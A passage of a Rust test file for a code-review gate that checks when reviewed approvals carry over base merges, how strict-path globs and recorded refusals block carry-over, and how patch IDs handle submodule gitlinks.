    assert_eq!(for_head(repo, &h), Freshness::Strict);
    assert_eq!(
        carry_over_for_refusal(&site, PR, &moved(&approved, &h)).unwrap(),
        Err(CarryOverRefusal::StrictPolicy)
    );
    assert_eq!(
        carry_events(repo, &h).len(),
        1,
        "strict does not replace the historical proof"
    );
}

// trace:STORY-2763 | ai:codex
#[test]
fn review_watch_current_base_tree_accepts_overlap_and_types_textual_conflict() {
    use crate::gate::review_freshness::{landed_tree, NeedsRework};
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["checkout", "--quiet", "main"]);
    set_line(repo, "a.txt", 25, "main changed this distant hunk");
    let base = commit(repo, "same file without conflict");
    let tree = landed_tree(repo, &base, &approved).unwrap();
    let patch = git(repo, &["diff", &base, &tree]);
    assert!(patch.contains("reviewed change"));
    assert!(!patch.contains("main changed this distant hunk"));
    set_line(repo, "a.txt", 5, "main competes with the reviewed hunk");
    let conflicting = commit(repo, "textual conflict");
    let error = landed_tree(repo, &conflicting, &approved).unwrap_err();
    assert!(error.is::<NeedsRework>(), "{error:#}");
}

// AC4: a trusted `freshness_strict_paths` glob raises a fast project to strict
// for a PR whose own diff (merge-base(trusted base, head)..head) touches it:
// carry-over is refused, so the review is a full one. A PR that does not touch
// the glob keeps the fast policy.
// trace:STORY-2763 | ai:claude
#[test]
fn review_watch_strict_path_glob_refuses_carry_over_under_fast_policy() {
    use crate::gate::review_freshness::{for_head, Freshness};
    let _env = crate::test_env::EnvVarsGuard::apply(&[("AIDA_CONTAINED", None)]);
    for (glob, expected) in [("a.*", Freshness::Strict), ("gate/**", Freshness::Fast)] {
        let (tmp, approved) = fixture();
        let repo = tmp.path();
        git(repo, &["checkout", "--quiet", "main"]);
        write(
            repo,
            ".aida/config.toml",
            &format!("[review]\nfreshness = 'fast'\nfreshness_strict_paths = ['{glob}']\n"),
        );
        commit(repo, "operator protects a path");
        publish_main(repo);
        git(repo, &["checkout", "--quiet", "pr"]);
        let h = clean_merge(repo);
        // b.txt and the config arrive from the base: only the PR's own a.txt
        // edit is in merge-base(base, head)..head.
        assert_eq!(for_head(repo, &h), expected, "glob {glob}");
        let site = CarryOverSite::new(repo, Some("main"));
        let answer = carry_over_for_refusal(&site, PR, &moved(&approved, &h)).unwrap();
        if expected == Freshness::Strict {
            assert_eq!(answer, Err(CarryOverRefusal::StrictPolicy));
            assert!(proof_event(repo, &h).is_none());
        } else {
            assert!(answer.is_ok(), "{answer:?}");
        }
    }
}

/// A verdict on `change`'s ledger for `spec`, as `aida review record
/// <spec> --pr <change>` leaves it.
fn ledger_verdict(repo: &Path, change: u64, spec: &str, verdict: &str, sha: &str) {
    use crate::gate::ledger;
    let record = serde_json::json!({"verdict": verdict, "reviewed_sha": sha,
        "recorded_by": "reviewer-b", "recorded_at": "2026-11-13T00:00:00Z"});
    let path = crate::gate::review_verdict::verdict_path(repo, &format!("PR-{change}"));
    ledger::record_verdict_at(
        &path,
        record.as_object().unwrap(),
        Some(&crate::gate::canon::GateSpec::with_key(spec, None)),
    )
    .unwrap();
}

// Train 9: promotion #3966 named 45 specs in its car body. Two of them had a
// refusal recorded for an unrelated change, and that stopped an approval
// that had carried over a clean base merge. A refusal of another change at
// another commit says nothing about this one.
// trace:BUG-2569 | ai:claude
#[test]
fn bug_2569_a_refusal_of_another_change_does_not_stop_a_carried_approval() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let h = clean_merge(repo);
    let ids = vec!["BUG-9".to_string()];
    let elsewhere = "c".repeat(40);
    record_corpus_verdict(repo, &format!("PR-{PR}"), "approved", &approved);
    ledger_verdict(repo, 99, "BUG-9", "request-changes", &elsewhere);
    corpus_gate(repo, &ids, "main", &h)
        .expect("another change's refusal at another commit is not about this head");
    assert!(proof_event(repo, &h).is_some());
}

// What still stops the carry-over: a refusal of this change under a spec
// key, and another change's refusal recorded at this very head.
// trace:BUG-2569 | ai:claude
#[test]
fn bug_2569_this_changes_refusal_and_a_refusal_at_this_head_still_stop_it() {
    let ids = vec!["BUG-9".to_string()];

    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let h = clean_merge(repo);
    record_corpus_verdict(repo, &format!("PR-{PR}"), "approved", &approved);
    ledger_verdict(repo, PR, "BUG-9", "request-changes", &"c".repeat(40));
    assert!(
        corpus_gate(repo, &ids, "main", &h).is_err(),
        "this change's own refusal under a spec key stands"
    );

    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let h = clean_merge(repo);
    record_corpus_verdict(repo, &format!("PR-{PR}"), "approved", &approved);
    ledger_verdict(repo, 99, "BUG-9", "request-changes", &h);
    let text = format!("{:#}", corpus_gate(repo, &ids, "main", &h).unwrap_err());
    assert!(text.contains("outstanding"), "{text}");
}

// A change merged ahead of its review and refused afterwards rides inside
// every head that contains its commit. Its refusal stops a carried approval
// while it stands and the commit is in the head, and only then.
// trace:BUG-2569 | ai:claude
#[test]
fn bug_2569_a_standing_refusal_of_a_commit_in_the_head_stops_the_carry_over() {
    let ids = vec!["BUG-9".to_string()];
    let carried = |after: &dyn Fn(&Path, &str, &str)| {
        let (tmp, approved) = fixture();
        let repo = tmp.path();
        let h = clean_merge(repo);
        record_corpus_verdict(repo, &format!("PR-{PR}"), "approved", &approved);
        after(repo, &approved, &h);
        corpus_gate(repo, &ids, "main", &h)
    };

    // The refused commit is in the head and change 99 still stands refused.
    let stands = carried(&|repo, approved, _| {
        ledger_verdict(repo, 99, "BUG-9", "request-changes", approved);
    });
    assert!(
        stands.is_err(),
        "a standing refusal inside the head stops it"
    );

    // Change 99 was approved afterwards: the refusal is a past round.
    carried(&|repo, approved, _| {
        ledger_verdict(repo, 99, "BUG-9", "request-changes", approved);
        ledger_verdict(repo, 99, "BUG-8", "approved", &"d".repeat(40));
    })
    .expect("a refusal its own change has since been approved past does not count");

    // Change 99 stands refused, at a commit this head does not contain.
    carried(&|repo, _, h| {
        let tree = format!("{h}^{{tree}}");
        let outside = git(repo, &["commit-tree", &tree, "-p", h, "-m", "outside"]);
        ledger_verdict(repo, 99, "BUG-9", "request-changes", &outside);
    })
    .expect("a refused commit outside the head is not part of what merges");
}

#[test]
fn bug_2900_strict_glob_catches_ignored_gitlinks() {
    use crate::gate::review_freshness::{for_head, Freshness};
    use crate::test_git::submodule;

    let path = "strict/vendor";
    let modes = submodule::IGNORE_SETTINGS.map(|setting| {
        let temp = submodule::repo();
        let repo = temp.path();
        std::fs::create_dir(repo.join(".aida")).unwrap();
        write(
            repo,
            ".aida/config.toml",
            "[review]\nfreshness = 'fast'\nfreshness_strict_paths = ['strict/**']\n",
        );
        git(repo, &["add", "-f", ".aida/config.toml"]);
        let base = submodule::commit(repo, "protect strict paths");
        assert_eq!(for_head(repo, &base), Freshness::Fast);
        git(repo, &["checkout", "-qb", "pr"]);
        submodule::stage(repo, path, &base);
        let head = submodule::commit(repo, "add strict gitlink");
        submodule::hide(repo, path, setting);
        for_head(repo, &head)
    });
    assert_eq!(
        modes,
        [Freshness::Strict; 2],
        "repository config, then .gitmodules"
    );
}

#[test]
fn bug_2900_patch_id_distinguishes_gitlink_targets() {
    use crate::test_git::submodule;

    let distinct = ["config", "gitmodules", "log"].map(|setting| {
        let temp = submodule::repo();
        let repo = temp.path();
        let path = "vendor";
        let first = git(repo, &["rev-parse", "HEAD"]);
        write(repo, "text", "initial\n");
        git(repo, &["add", "text"]);
        let base = submodule::commit(repo, "base");
        let ids = [&first, &base].map(|target| {
            git(repo, &["reset", "-q", "--hard", &base]);
            write(repo, "text", "edited\n");
            git(repo, &["add", "text"]);
            submodule::stage(repo, path, target);
            let head = submodule::commit(repo, "same text edit");
            submodule::hide(repo, path, setting);
            patch_id(repo, &base, &head).unwrap()
        });
        ids[0] != ids[1]
    });
    assert_eq!(
        distinct, [true; 3],
        "repository config, .gitmodules, then log"
    );
}

#[test]
fn bug_2900_patch_id_without_gitlinks_is_stable() {
    use crate::test_git::submodule;

    let temp = submodule::repo();
    let repo = temp.path();
    let base = git(repo, &["rev-parse", "HEAD"]);
    write(repo, "text", "ordinary edit\n");
    git(repo, &["add", "text"]);
    let head = submodule::commit(repo, "add regular file");
    let original = patch_id(repo, &base, &head).unwrap();
    for setting in ["config", "gitmodules", "log"] {
        submodule::hide(repo, "vendor", setting);
        assert_eq!(patch_id(repo, &base, &head).unwrap(), original, "{setting}");
    }
}
